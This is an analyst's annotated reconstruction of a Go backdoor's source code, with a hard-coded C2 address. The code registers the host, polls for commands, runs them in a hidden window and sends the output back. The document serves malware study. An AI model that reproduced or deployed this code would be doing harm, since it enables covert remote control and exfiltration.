// GAMYBEAR backdoor — reconstructed Go source
// =============================================
//
// Author of reconstruction: Yanky Wilson <github.com/yankywilson>
// Source: derived from static analysis of svshosts.exe
//   SHA-256: f4cfbd86609b558a76e43a8da7a47b211d4c498d1167b65bf43aa199e4a252fd
// Embedded DWARF source path: Z:/Builder/out/g4myb34r_backdoor.go
// Compiler: go1.21.0
//
// CONFIDENCE: HIGH.
//
// This reconstruction is derived from Ghidra decompiler output combined with
// the embedded DWARF debug info (variable names, struct field names, source
// line numbers). Control flow has been verified against assembly. Specific
// numeric constants (sleep durations, file modes) have been verified against
// the binary.
//
// Items that are *not* exact reproductions of operator source:
//   - Whitespace and comments are author additions
//   - Variable names for short-lived locals were reconstructed where DWARF
//     symbols were unavailable
//   - The wg.Add() count in main.main is shown as 3 — the literal count was
//     obscured by Ghidra's analysis; the binary spawns three goroutines so
//     three is the inferred value
//
// This file is *not* compilable as-is. It serves as a high-fidelity
// reference for the malware's structure and control flow.

package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/google/uuid"
)

// -----------------------------------------------------------------------------
// Types
// -----------------------------------------------------------------------------

// Config is the per-bot identity record. Used both as the on-disk persistence
// schema (with the json:"update_server" tag controlling the URL field name)
// and as the in-memory state shared across goroutines.
type Config struct {
	C2_URL   string `json:"update_server"`
	UUID     string
	HOSTNAME string
	IP       string
}

// Response is the C2-to-bot message shape, used only to unmarshal commands
// received from /c2/get_commands/<UUID>. Note that the bot-to-C2 result
// message is *not* a defined type — it is constructed as an inline
// map[string]string in main.executor.
type Response struct {
	Command   string
	Arguments string
}

// -----------------------------------------------------------------------------
// main.confExist — line 33
// "Load or register": reads the persistence file, or triggers first-run
// registration if the file does not exist.
// -----------------------------------------------------------------------------

func confExist(url string) Config {
	config := &Config{}

	path := os.Getenv("APPDATA") + "\\updater.json"

	data, err := os.ReadFile(path)
	if err != nil {
		// First run — register with C2 and use the JSON bytes register returns
		// as the source for our local Config.
		data = register(url)
	}

	if err := json.Unmarshal(data, config); err != nil {
		fmt.Fprintf(os.Stdout, "%s", err) // debug print
	}

	return *config
}

// -----------------------------------------------------------------------------
// main.register — line 46
// First-time setup: generate UUID, fingerprint host, write persistence file,
// POST registration beacon to C2.
// -----------------------------------------------------------------------------

func register(url string) []byte {
	// 1. Generate UUID via google/uuid v1.6.0
	botUUID := uuid.NewString()

	// 2. Collect hostname via whoami.exe.
	//    NOTE: output is NOT trimmed of trailing \r\n before base64 encoding.
	//    Every observed beacon hostname therefore carries the suffix "DQo=".
	whoamiOut, err := exec.Command("whoami").Output()
	if err != nil {
		fmt.Fprintf(os.Stdout, "%s", err)
	}
	hostnameB64 := base64.StdEncoding.EncodeToString(whoamiOut)

	// 3. Collect IP via wmic.
	//    NOTE: wmic.exe is removed on Windows 11 22H2 and later — this call
	//    returns an error and an empty byte slice on modern Windows, leading
	//    to an empty ip_address field in beacons.
	wmicOut, err := exec.Command("wmic", "nicconfig", "where", "IPEnabled=true", "get", "IPAddress").Output()
	if err != nil {
		fmt.Fprintf(os.Stdout, "%s", err)
	}
	ipB64 := base64.StdEncoding.EncodeToString(wmicOut)

	// 4. Persist Config to disk at %APPDATA%\updater.json
	config := Config{
		C2_URL:   url,
		UUID:     botUUID,
		HOSTNAME: hostnameB64,
		IP:       ipB64,
	}

	configJSON, err := json.Marshal(config)
	if err != nil {
		fmt.Fprintf(os.Stdout, "%s", err)
	}

	persistencePath := os.Getenv("APPDATA") + "\\updater.json"
	if err := os.WriteFile(persistencePath, configJSON, 0o644); err != nil {
		fmt.Fprintf(os.Stdout, "%s", err)
	}

	// 5. Construct the OVER-THE-WIRE registration payload.
	//    Note this is a DIFFERENT schema than the persisted file:
	//      - on disk:   {C2_URL/update_server, UUID, HOSTNAME, IP}
	//      - on wire:   {uuid, hostname, ip_address}  (snake_case map)
	payloadInfo := map[string]string{
		"uuid":       botUUID,
		"hostname":   hostnameB64,
		"ip_address": ipB64, // NOTE: snake_case "ip_address", not "ip"
	}

	payloadJSON, err := json.Marshal(payloadInfo)
	if err != nil {
		fmt.Fprintf(os.Stdout, "%s", err)
	}

	// 6. POST to /register using DefaultClient. This is the source of the TLS
	//    failure: net/http.DefaultClient uses net/http.DefaultTransport which
	//    has an empty *tls.Config — strict validation against system trust.
	resp, err := http.DefaultClient.Post(
		url+"/register",
		"application/json",
		bytes.NewBuffer(payloadJSON),
	)
	if err != nil {
		fmt.Fprintf(os.Stdout, "%s", err)
	}

	// 7. Decode the C2 response into a generic map — but never use it.
	//    This is the bidirectional protocol's unused server-to-bot direction
	//    on the registration endpoint.
	if resp != nil && resp.Body != nil {
		defer resp.Body.Close() // main.register.func1
		res := map[string]interface{}{}
		if err := json.NewDecoder(resp.Body).Decode(&res); err != nil {
			fmt.Fprintf(os.Stdout, "%s", err)
		}
	}

	// 8. Return the persisted JSON bytes so confExist can unmarshal them.
	return configJSON
}

// -----------------------------------------------------------------------------
// main.listener — line 101
// Command polling goroutine. GETs /c2/get_commands/<UUID> every 15 seconds
// (5 seconds on error). Sends received commands on the commands channel.
// -----------------------------------------------------------------------------

func listener(config Config, commands chan string, wg *sync.WaitGroup) {
	defer wg.Done() // main.listener.func2

	// Defer panic-recovery closure (logs to stderr via log.Println).
	defer func() {
		if r := recover(); r != nil {
			log.Println(r) // main.listener.Println.func1
		}
	}()

	for {
		// Construct poll URL with the bot's UUID in the path.
		pollURL := config.C2_URL + "/c2/get_commands/" + config.UUID

		resp, err := http.DefaultClient.Get(pollURL)
		if err != nil {
			log.Println(err)
			time.Sleep(5 * time.Second)
			continue
		}

		body, err := io.ReadAll(resp.Body)
		if err != nil {
			time.Sleep(5 * time.Second)
			continue
		}
		resp.Body.Close()

		response := &Response{}
		if err := json.Unmarshal(body, response); err != nil {
			time.Sleep(5 * time.Second)
			continue
		}

		fmt.Println(response.Command, response.Arguments) // debug print

		// "Nop" is a 16-bit short literal compare in the binary
		// (0x6f4e == "No" little-endian, followed by 'p').
		if response.Command == "Nop" {
			time.Sleep(15 * time.Second)
		} else {
			// Send the command and arguments as two sequential strings on
			// the unbuffered channel. The executor must do two receives.
			commands <- response.Command
			commands <- response.Arguments
			time.Sleep(15 * time.Second)
		}
	}
}

// -----------------------------------------------------------------------------
// main.run_command — line 145
// Helper: executes an arbitrary command via os/exec with HideWindow set.
// Argument parsing is naive — strings.Split on " " breaks on quoted args.
// -----------------------------------------------------------------------------

func run_command(command, arguments string) []byte {
	var cmd *exec.Cmd

	if arguments == "" {
		cmd = exec.Command(command)
	} else {
		// NAIVE: a quoted arg containing spaces will be split into multiple tokens.
		args := strings.Split(arguments, " ")
		cmd = exec.Command(command, args...)
	}

	// Suppress console window (CREATE_NO_WINDOW behavior on Windows).
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}

	output, err := cmd.Output()
	if err != nil {
		fmt.Fprintf(os.Stdout, "%s", err) // debug print
	}

	return output
}

// -----------------------------------------------------------------------------
// main.executor — line 167
// Reads commands from the listener channel, runs them, and forwards results
// to the sender channel as a map[string]string.
// -----------------------------------------------------------------------------

func executor(config Config, commands chan string, results chan map[string]string, wg *sync.WaitGroup) {
	defer wg.Done() // main.executor.func1

	for {
		// Pair-receive: command then arguments.
		command := <-commands
		arguments := <-commands

		output := run_command(command, arguments)
		outputB64 := base64.StdEncoding.EncodeToString(output)

		// Build the result message as an inline map (no struct type defined).
		result := map[string]string{
			"uuid":    config.UUID,
			"command": command,
			"output":  outputB64,
		}

		fmt.Fprintf(os.Stdout, "command executed: %s", command) // debug
		results <- result
		fmt.Fprintln(os.Stdout, "result enqueued") // debug
	}
}

// -----------------------------------------------------------------------------
// main.sender — line 183
// Reads results from the executor channel and POSTs them to /c2/command_out/<UUID>.
// CRITICAL: uses log.Fatal on POST error — process terminates on first failure.
// -----------------------------------------------------------------------------

func sender(config Config, results chan map[string]string, wg *sync.WaitGroup) {
	defer wg.Done() // main.sender.func1

	for {
		result := <-results

		body, err := json.Marshal(result)
		if err != nil {
			fmt.Fprintf(os.Stdout, "%s", err)
		}

		sendURL := config.C2_URL + "/c2/command_out/" + config.UUID

		resp, err := http.DefaultClient.Post(
			sendURL,
			"application/json",
			bytes.NewBuffer(body),
		)

		if err != nil {
			// CRITICAL FLAW: log.Fatal calls os.Exit(1).
			// A single failed POST kills the entire bot.
			log.Fatal(err)
		}

		// Decode response into a generic map — but never use it.
		res := map[string]interface{}{}
		if err := json.NewDecoder(resp.Body).Decode(&res); err != nil {
			// (errors silently dropped here in the binary)
		}
	}
}

// -----------------------------------------------------------------------------
// main.main — line 208
// Coordinator: initialize config, allocate channels, spawn three goroutines.
// -----------------------------------------------------------------------------

func main() {
	url := "https://185.223.93.102"

	config := confExist(url)

	fmt.Fprintln(os.Stdout, config.UUID) // debug print: bot UUID to stdout

	wg := &sync.WaitGroup{}
	wg.Add(3)

	commands := make(chan string)
	results := make(chan map[string]string)

	go listener(config, commands, wg) // main.main.func1
	go executor(config, commands, results, wg) // main.main.func2
	go sender(config, results, wg) // main.main.func3

	wg.Wait()

	close(commands)
	close(results)
}
